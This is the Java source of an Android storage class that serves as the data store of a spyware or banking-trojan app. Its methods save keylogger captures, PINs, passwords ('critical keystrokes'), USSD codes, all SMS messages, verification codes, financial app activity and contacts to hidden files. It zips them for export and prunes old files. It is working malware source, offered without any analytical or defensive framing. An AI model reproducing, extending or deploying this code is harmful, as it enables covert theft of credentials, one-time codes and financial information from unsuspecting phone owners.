package com.security.system;

import android.content.Context;
import android.util.Log;
import java.io.*;
import java.text.SimpleDateFormat;
import java.util.*;
import java.util.zip.ZipEntry;
import java.util.zip.ZipOutputStream;

public class DataStorageManager {
    private static final String TAG = "DataStorageManager";
    private static final String DATA_DIRECTORY = "SystemData";
    private static final String EXPORT_DIRECTORY = "SystemExports";
    private static final String BACKUP_DIRECTORY = "SystemBackups";
    
    private static final long MAX_FILE_SIZE = 10 * 1024 * 1024; // 10MB
    private static final long CLEANUP_THRESHOLD = 7 * 24 * 60 * 60 * 1000; // 7 days
    
    private Context context;
    private File dataDir;
    private File exportDir;
    private File backupDir;
    private SimpleDateFormat timestampFormat;
    
    public DataStorageManager(Context context) {
        this.context = context;
        this.timestampFormat = new SimpleDateFormat("yyyy-MM-dd HH:mm:ss.SSS", Locale.US);
        initializeDirectories();
    }
    
    private void initializeDirectories() {
        try {
            // Internal storage for sensitive data
            dataDir = new File(context.getFilesDir(), DATA_DIRECTORY);
            if (!dataDir.exists()) {
                if (dataDir.mkdirs()) {
                    Log.i(TAG, "Data directory created: " + dataDir.getAbsolutePath());
                }
            }
            
            // External storage for exports (accessible without root)
            File externalDir = context.getExternalFilesDir(null);
            if (externalDir != null) {
                exportDir = new File(externalDir, EXPORT_DIRECTORY);
                if (!exportDir.exists()) {
                    if (exportDir.mkdirs()) {
                        Log.i(TAG, "Export directory created: " + exportDir.getAbsolutePath());
                    }
                }
                
                backupDir = new File(externalDir, BACKUP_DIRECTORY);
                if (!backupDir.exists()) {
                    if (backupDir.mkdirs()) {
                        Log.i(TAG, "Backup directory created: " + backupDir.getAbsolutePath());
                    }
                }
            } else {
                // Fallback to internal storage
                exportDir = new File(context.getFilesDir(), EXPORT_DIRECTORY);
                backupDir = new File(context.getFilesDir(), BACKUP_DIRECTORY);
                if (!exportDir.exists()) exportDir.mkdirs();
                if (!backupDir.exists()) backupDir.mkdirs();
            }
            
            Log.i(TAG, "Storage directories initialized successfully");
            
        } catch (Exception e) {
            Log.e(TAG, "Error initializing directories", e);
        }
    }
    
    public void initializeStorage() {
        Log.i(TAG, "Initializing data storage system");
        cleanupOldData(); // Clean up on startup
    }
    
    // ==================== KEYLOGGER DATA STORAGE ====================
    
    // Basic keylog storage
    public synchronized void storeKeylogData(String data) {
        try {
            File keylogFile = getCurrentKeylogFile();
            writeToFile(keylogFile, data, true);
            Log.d(TAG, "Stored keylog data: " + data.length() + " chars");
            
        } catch (Exception e) {
            Log.e(TAG, "Error storing keylog data", e);
        }
    }
    
    // Detailed keylog storage with metadata
    public synchronized void storeKeylogData(String packageName, int eventType, String data, String timestamp) {
        try {
            File keylogFile = getCurrentKeylogFile();
            String entry = String.format(Locale.US,
                "[SEQ:%d|TIME:%s|APP:%s|TYPE:%d] %s\n",
                getNextSequence("keylog"), timestamp, packageName, eventType, data);
            
            writeToFile(keylogFile, entry, true);
            
        } catch (Exception e) {
            Log.e(TAG, "Error storing detailed keylog data", e);
        }
    }
    
    // USSD Command storage from keylogger
    public synchronized void storeUSSDCommand(String ussdCode, String context, String timestamp) {
        try {
            File ussdFile = new File(dataDir, "ussd_commands_detailed.txt");
            String entry = String.format(Locale.US,
                "[%s] USSD:%s | CONTEXT:%s\n", timestamp, ussdCode, context);
            
            writeToFile(ussdFile, entry, true);
            Log.i(TAG, "Stored USSD command: " + ussdCode);
            
        } catch (Exception e) {
            Log.e(TAG, "Error storing USSD command", e);
        }
    }
    
    // PIN Entry storage from keylogger
    public synchronized void storePINEntry(String pin, String source, String context, String timestamp) {
        try {
            File pinFile = new File(dataDir, "pin_entries_detailed.txt");
            String entry = String.format(Locale.US,
                "[%s] PIN:%s | SOURCE:%s | CONTEXT:%s\n", 
                timestamp, pin, source, context);
            
            writeToFile(pinFile, entry, true);
            Log.i(TAG, "Stored PIN entry: " + pin + " from " + source);
            
        } catch (Exception e) {
            Log.e(TAG, "Error storing PIN entry", e);
        }
    }
    
    // Financial app activity storage from keylogger
    public synchronized void storeFinancialAppActivity(String packageName, String activity, String data, String timestamp) {
        try {
            File financialAppFile = new File(dataDir, "financial_app_activity.txt");
            String entry = String.format(Locale.US,
                "[%s] APP:%s | ACTIVITY:%s | DATA:%s\n",
                timestamp, packageName, activity, data);
            
            writeToFile(financialAppFile, entry, true);
            Log.d(TAG, "Stored financial app activity: " + packageName);
            
        } catch (Exception e) {
            Log.e(TAG, "Error storing financial app activity", e);
        }
    }
    
    // Contact information storage from keylogger
    public synchronized void storeContactInfo(String contactName, String phoneNumber, String context, String timestamp) {
        try {
            File contactsFile = new File(dataDir, "captured_contacts.txt");
            String entry = String.format(Locale.US,
                "[%s] CONTACT:%s | PHONE:%s | CONTEXT:%s\n",
                timestamp, contactName, phoneNumber, context);
            
            writeToFile(contactsFile, entry, true);
            Log.i(TAG, "Stored contact info: " + contactName);
            
        } catch (Exception e) {
            Log.e(TAG, "Error storing contact info", e);
        }
    }
    
    // Critical keystroke storage (passwords, sensitive data)
    public synchronized void storeCriticalKeystroke(String packageName, String data, String context, String timestamp) {
        try {
            File criticalKeysFile = new File(dataDir, "critical_keystrokes.txt");
            String entry = String.format(Locale.US,
                "[CRITICAL|%s|%s|%s] %s\n",
                timestamp, packageName, context, data);
            
            writeToFile(criticalKeysFile, entry, true);
            Log.i(TAG, "Stored critical keystroke from: " + packageName);
            
        } catch (Exception e) {
            Log.e(TAG, "Error storing critical keystroke", e);
        }
    }
    
    // ==================== SMS DATA STORAGE ====================
    
    // Basic SMS storage
    public synchronized void storeSMSData(String logEntry) {
        try {
            File smsFile = getCurrentSMSFile();
            writeToFile(smsFile, logEntry, true);
            
        } catch (Exception e) {
            Log.e(TAG, "Error storing SMS data", e);
        }
    }
    
    // Store ALL SMS without filtering
    public synchronized void storeAllSMS(String logEntry) {
        try {
            File allSmsFile = new File(dataDir, "ALL_SMS_CAPTURED.txt");
            writeToFile(allSmsFile, logEntry, true);
            
        } catch (Exception e) {
            Log.e(TAG, "Error storing all SMS", e);
        }
    }
    
    // Batch SMS storage
    public synchronized void storeSMSBatch(String batchData) {
        try {
            String timestamp = new SimpleDateFormat("yyyyMMdd_HHmmss").format(new Date());
            File batchFile = new File(dataDir, "sms_batch_" + timestamp + ".txt");
            writeToFile(batchFile, batchData, false);
            Log.i(TAG, "Stored SMS batch: " + batchFile.getName());
            
        } catch (Exception e) {
            Log.e(TAG, "Error storing SMS batch", e);
        }
    }
    
    // Critical SMS storage
    public synchronized void storeCriticalSMS(SMSData smsData) {
        try {
            File criticalFile = new File(dataDir, "critical_sms.txt");
            String entry = String.format(Locale.US,
                "[CRITICAL|%s|%s|%s] %s\n",
                timestampFormat.format(new Date(smsData.timestamp)),
                smsData.sender, smsData.type, smsData.body);
            
            writeToFile(criticalFile, entry, true);
            Log.i(TAG, "Stored critical SMS from: " + smsData.sender);
            
        } catch (Exception e) {
            Log.e(TAG, "Error storing critical SMS", e);
        }
    }
    
    // Store SMS by priority for better organization
    public synchronized void storeSMSByPriority(SMSData smsData) {
        try {
            String timestamp = timestampFormat.format(new Date(smsData.timestamp));
            String entry = String.format(Locale.US,
                "[%s] FROM:%s | TYPE:%s | BODY:%s\n",
                timestamp, smsData.sender, smsData.type, smsData.body);
            
            // Store in priority-specific files
            switch (smsData.priority) {
                case "CRITICAL":
                    File criticalFile = new File(dataDir, "CRITICAL_SMS.txt");
                    writeToFile(criticalFile, entry, true);
                    break;
                case "HIGH":
                    File highFile = new File(dataDir, "HIGH_PRIORITY_SMS.txt");
                    writeToFile(highFile, entry, true);
                    break;
                case "MEDIUM":
                    File mediumFile = new File(dataDir, "MEDIUM_PRIORITY_SMS.txt");
                    writeToFile(mediumFile, entry, true);
                    break;
                case "LOW":
                    File lowFile = new File(dataDir, "LOW_PRIORITY_SMS.txt");
                    writeToFile(lowFile, entry, true);
                    break;
                default:
                    // Store in main file
                    storeSMSData(entry);
            }
            
        } catch (Exception e) {
            Log.e(TAG, "Error storing SMS by priority", e);
        }
    }
    
    // ==================== FINANCIAL & VERIFICATION DATA ====================
    
    // Verification code storage
    public synchronized void storeVerificationCode(String sender, String code, String context, long timestamp) {
        try {
            File codeFile = new File(dataDir, "verification_codes.txt");
            String entry = String.format(Locale.US,
                "[%s] SENDER:%s | CODE:%s | CONTEXT:%s\n",
                timestampFormat.format(new Date(timestamp)), sender, code, context);
            
            writeToFile(codeFile, entry, true);
            Log.i(TAG, "Stored verification code: " + code + " from " + sender);
            
        } catch (Exception e) {
            Log.e(TAG, "Error storing verification code", e);
        }
    }
    
    // Financial data storage
    public synchronized void storeFinancialData(String sender, String body, List<String> amounts, List<String> accounts, long timestamp) {
        try {
            File financialFile = new File(dataDir, "financial_data.txt");
            
            StringBuilder entry = new StringBuilder();
            entry.append(String.format(Locale.US, "[%s] SENDER:%s\n", 
                timestampFormat.format(new Date(timestamp)), sender));
            entry.append(String.format("BODY: %s\n", body));
            
            if (!amounts.isEmpty()) {
                entry.append(String.format("AMOUNTS: %s\n", String.join(", ", amounts)));
            }
            
            if (!accounts.isEmpty()) {
                entry.append(String.format("ACCOUNTS: %s\n", String.join(", ", accounts)));
            }
            
            entry.append("---\n");
            
            writeToFile(financialFile, entry.toString(), true);
            Log.i(TAG, "Stored financial data from: " + sender);
            
        } catch (Exception e) {
            Log.e(TAG, "Error storing financial data", e);
        }
    }
    
    public synchronized void storeFinancialData(String packageName, String data, String timestamp) {
        try {
            File financialFile = new File(dataDir, "financial_transactions.txt");
            String entry = String.format(Locale.US, "[%s|%s] %s\n", timestamp, packageName, data);
            writeToFile(financialFile, entry, true);
            
        } catch (Exception e) {
            Log.e(TAG, "Error storing financial app data", e);
        }
    }
    
    // ==================== OTHER DATA TYPES ====================
    
    // USSD data storage
    public synchronized void storeUSSDData(String ussdData, String timestamp) {
        try {
            File ussdFile = new File(dataDir, "ussd_commands.txt");
            String entry = String.format(Locale.US, "[%s] %s\n", timestamp, ussdData);
            writeToFile(ussdFile, entry, true);
            Log.d(TAG, "Stored USSD data: " + ussdData);
            
        } catch (Exception e) {
            Log.e(TAG, "Error storing USSD data", e);
        }
    }
    
    // PIN data storage
    public synchronized void storePINDATA(String pinData, String timestamp) {
        try {
            File pinFile = new File(dataDir, "pin_entries.txt");
            String entry = String.format(Locale.US, "[%s] %s\n", timestamp, pinData);
            writeToFile(pinFile, entry, true);
            Log.i(TAG, "Stored PIN data: " + pinData);
            
        } catch (Exception e) {
            Log.e(TAG, "Error storing PIN data", e);
        }
    }
    
    // Critical data storage
    public synchronized void storeCriticalData(String packageName, String data, String timestamp) {
        try {
            File criticalFile = new File(dataDir, "critical_data.txt");
            String entry = String.format(Locale.US, "[CRITICAL|%s|%s] %s\n", timestamp, packageName, data);
            writeToFile(criticalFile, entry, true);
            Log.i(TAG, "Stored critical data from: " + packageName);
            
        } catch (Exception e) {
            Log.e(TAG, "Error storing critical data", e);
        }
    }
    
    // Device info storage
    public synchronized void storeDeviceInfo(String deviceInfo) {
        try {
            File infoFile = new File(dataDir, "device_info.txt");
            String entry = String.format(Locale.US, "[%s] %s\n", 
                timestampFormat.format(new Date()), deviceInfo);
            
            writeToFile(infoFile, entry, true);
            Log.i(TAG, "Stored device info");
            
        } catch (Exception e) {
            Log.e(TAG, "Error storing device info", e);
        }
    }
    
    // Encrypted backup storage
    public synchronized void storeEncryptedBackup(byte[] encryptedData, String type) {
        try {
            String timestamp = new SimpleDateFormat("yyyyMMdd_HHmmss").format(new Date());
            String filename = String.format("encrypted_%s_%s.dat", type, timestamp);
            File encryptedFile = new File(backupDir, filename);
            
            FileOutputStream fos = new FileOutputStream(encryptedFile);
            fos.write(encryptedData);
            fos.close();
            
            Log.i(TAG, "Stored encrypted backup: " + filename);
            
        } catch (Exception e) {
            Log.e(TAG, "Error storing encrypted backup", e);
        }
    }
    
    // ==================== FILE MANAGEMENT ====================
    
    private File getCurrentKeylogFile() {
        return getCurrentDataFile("keylogs", "kl");
    }
    
    private File getCurrentSMSFile() {
        return getCurrentDataFile("sms_messages", "sms");
    }
    
    private synchronized File getCurrentDataFile(String baseName, String prefix) {
        try {
            File currentFile = new File(dataDir, baseName + "_current.txt");
            
            // Rotate file if it's too large
            if (currentFile.exists() && currentFile.length() > MAX_FILE_SIZE) {
                String timestamp = new SimpleDateFormat("yyyyMMdd_HHmmss").format(new Date());
                File archivedFile = new File(dataDir, 
                    String.format("%s_%s_%d.txt", prefix, timestamp, System.currentTimeMillis()));
                
                if (currentFile.renameTo(archivedFile)) {
                    Log.i(TAG, "Rotated data file: " + archivedFile.getName());
                    return new File(dataDir, baseName + "_current.txt"); // Create new current file
                } else {
                    Log.e(TAG, "Failed to rotate data file: " + currentFile.getName());
                }
            }
            
            return currentFile;
            
        } catch (Exception e) {
            Log.e(TAG, "Error getting current data file", e);
            return new File(dataDir, baseName + "_emergency.txt");
        }
    }
    
    // ==================== DATA EXPORT ====================
    
    public synchronized String exportAllData() {
        try {
            String timestamp = new SimpleDateFormat("yyyyMMdd_HHmmss").format(new Date());
            String zipFileName = String.format("system_data_export_%s.zip", timestamp);
            File zipFile = new File(exportDir, zipFileName);
            
            FileOutputStream fos = new FileOutputStream(zipFile);
            ZipOutputStream zos = new ZipOutputStream(fos);
            
            // Add all data files to zip
            int fileCount = addDataFilesToZip(zos);
            
            // Add manifest
            addManifestToZip(fileCount, zos);
            
            zos.close();
            fos.close();
            
            Log.i(TAG, "Data exported successfully: " + zipFile.getAbsolutePath() + " (" + fileCount + " files)");
            return zipFile.getAbsolutePath();
            
        } catch (Exception e) {
            Log.e(TAG, "Error exporting data", e);
            return null;
        }
    }
    
    private int addDataFilesToZip(ZipOutputStream zos) throws IOException {
        int fileCount = 0;
        File[] dataFiles = dataDir.listFiles();
        
        if (dataFiles != null) {
            for (File file : dataFiles) {
                if (file.isFile() && file.length() > 0) {
                    addFileToZip(file, zos);
                    fileCount++;
                }
            }
        }
        
        // Also include encrypted backups
        if (backupDir.exists()) {
            File[] backupFiles = backupDir.listFiles();
            if (backupFiles != null) {
                for (File file : backupFiles) {
                    if (file.isFile() && file.length() > 0) {
                        addFileToZip(file, zos);
                        fileCount++;
                    }
                }
            }
        }
        
        return fileCount;
    }
    
    private void addFileToZip(File file, ZipOutputStream zos) throws IOException {
        FileInputStream fis = new FileInputStream(file);
        ZipEntry zipEntry = new ZipEntry(file.getName());
        zipEntry.setTime(file.lastModified());
        zos.putNextEntry(zipEntry);
        
        byte[] buffer = new byte[8192];
        int length;
        while ((length = fis.read(buffer)) > 0) {
            zos.write(buffer, 0, length);
        }
        
        zos.closeEntry();
        fis.close();
    }
    
    private void addManifestToZip(int fileCount, ZipOutputStream zos) throws IOException {
        String manifest = String.format(Locale.US,
            "=== SYSTEM DATA EXPORT MANIFEST ===\n" +
            "Generated: %s\n" +
            "Device: %s %s\n" +
            "Android: %s\n" +
            "Total Files: %d\n" +
            "Export Path: %s\n" +
            "Data Path: %s\n" +
            "=== END MANIFEST ===\n",
            new Date().toString(),
            android.os.Build.MANUFACTURER,
            android.os.Build.MODEL,
            android.os.Build.VERSION.RELEASE,
            fileCount,
            exportDir.getAbsolutePath(),
            dataDir.getAbsolutePath()
        );
        
        ZipEntry manifestEntry = new ZipEntry("manifest.txt");
        zos.putNextEntry(manifestEntry);
        zos.write(manifest.getBytes());
        zos.closeEntry();
    }
    
    // ==================== MAINTENANCE ====================
    
    public synchronized void cleanupOldData() {
        try {
            long cutoffTime = System.currentTimeMillis() - CLEANUP_THRESHOLD;
            int deletedCount = 0;
            
            // Clean data directory
            File[] dataFiles = dataDir.listFiles();
            if (dataFiles != null) {
                for (File file : dataFiles) {
                    if (file.lastModified() < cutoffTime && !file.getName().contains("current")) {
                        if (file.delete()) {
                            deletedCount++;
                        }
                    }
                }
            }
            
            // Clean backup directory
            if (backupDir.exists()) {
                File[] backupFiles = backupDir.listFiles();
                if (backupFiles != null) {
                    for (File file : backupFiles) {
                        if (file.lastModified() < cutoffTime) {
                            if (file.delete()) {
                                deletedCount++;
                            }
                        }
                    }
                }
            }
            
            if (deletedCount > 0) {
                Log.i(TAG, "Cleaned up " + deletedCount + " old data files");
            }
            
        } catch (Exception e) {
            Log.e(TAG, "Error cleaning up old data", e);
        }
    }
    
    public synchronized void cleanupOldSMSData() {
        try {
            long cutoffTime = System.currentTimeMillis() - (3 * 24 * 60 * 60 * 1000); // 3 days
            File[] dataFiles = dataDir.listFiles();
            int deletedCount = 0;
            
            if (dataFiles != null) {
                for (File file : dataFiles) {
                    if (file.getName().contains("sms") && 
                        file.lastModified() < cutoffTime && 
                        !file.getName().contains("current")) {
                        if (file.delete()) {
                            deletedCount++;
                        }
                    }
                }
            }
            
            if (deletedCount > 0) {
                Log.i(TAG, "Cleaned up " + deletedCount + " old SMS data files");
            }
            
        } catch (Exception e) {
            Log.e(TAG, "Error cleaning up old SMS data", e);
        }
    }
    
    // ==================== UTILITY METHODS ====================
    
    private void writeToFile(File file, String content, boolean append) {
        FileWriter fw = null;
        try {
            fw = new FileWriter(file, append);
            fw.write(content);
        } catch (IOException e) {
            Log.e(TAG, "Error writing to file: " + file.getName(), e);
        } finally {
            if (fw != null) {
                try {
                    fw.close();
                } catch (IOException e) {
                    Log.e(TAG, "Error closing file writer", e);
                }
            }
        }
    }
    
    private synchronized int getNextSequence(String type) {
        String prefKey = "sequence_" + type;
        int sequence = context.getSharedPreferences("DataStorage", Context.MODE_PRIVATE)
            .getInt(prefKey, 0) + 1;
        context.getSharedPreferences("DataStorage", Context.MODE_PRIVATE)
            .edit()
            .putInt(prefKey, sequence)
            .apply();
        return sequence;
    }
    
    // ==================== STATUS & INFO ====================
    
    public String getStorageStatus() {
        try {
            File[] dataFiles = dataDir.listFiles();
            long totalSize = 0;
            int fileCount = 0;
            
            if (dataFiles != null) {
                fileCount = dataFiles.length;
                for (File file : dataFiles) {
                    totalSize += file.length();
                }
            }
            
            return String.format(Locale.US, 
                "Files: %d | Size: %.2f MB | Data: %s | Export: %s",
                fileCount, totalSize / (1024.0 * 1024.0),
                dataDir.getAbsolutePath(),
                exportDir.getAbsolutePath());
            
        } catch (Exception e) {
            Log.e(TAG, "Error getting storage status", e);
            return "Storage Status: ERROR";
        }
    }
    
    public List<File> getExportableFiles() {
        List<File> exportFiles = new ArrayList<>();
        
        try {
            // Add all export directory files
            if (exportDir.exists() && exportDir.listFiles() != null) {
                Collections.addAll(exportFiles, exportDir.listFiles());
            }
            
            // Add current data files
            File[] dataFiles = dataDir.listFiles();
            if (dataFiles != null) {
                for (File file : dataFiles) {
                    if (file.isFile() && file.length() > 0) {
                        exportFiles.add(file);
                    }
                }
            }
            
        } catch (Exception e) {
            Log.e(TAG, "Error getting exportable files", e);
        }
        
        return exportFiles;
    }
    
    public File getExportDirectory() {
        return exportDir;
    }
    
    public File getDataDirectory() {
        return dataDir;
    }
    
    // ==================== DATA CLASSES ====================
    
    // SMS Data class - CAPTURES EVERYTHING
    public static class SMSData {
        public String sender;
        public String body;
        public long timestamp;
        public String serviceCenter;
        public String priority = "CAPTURE_ALL";
        public String type = "UNCLASSIFIED";
        
        @Override
        public String toString() {
            return String.format(Locale.US,
                "SMS{sender:%s, priority:%s, type:%s, body:%s}",
                sender, priority, type,
                body.length() > 30 ? body.substring(0, 30) + "..." : body
            );
        }
    }
    
    // Keylogger Data class
    public static class KeyloggerData {
        public String packageName;
        public int eventType;
        public String data;
        public long timestamp;
        public String context;
        
        @Override
        public String toString() {
            return String.format(Locale.US,
                "Keylog{app:%s, type:%d, data:%s}",
                packageName, eventType,
                data.length() > 50 ? data.substring(0, 50) + "..." : data
            );
        }
    }
}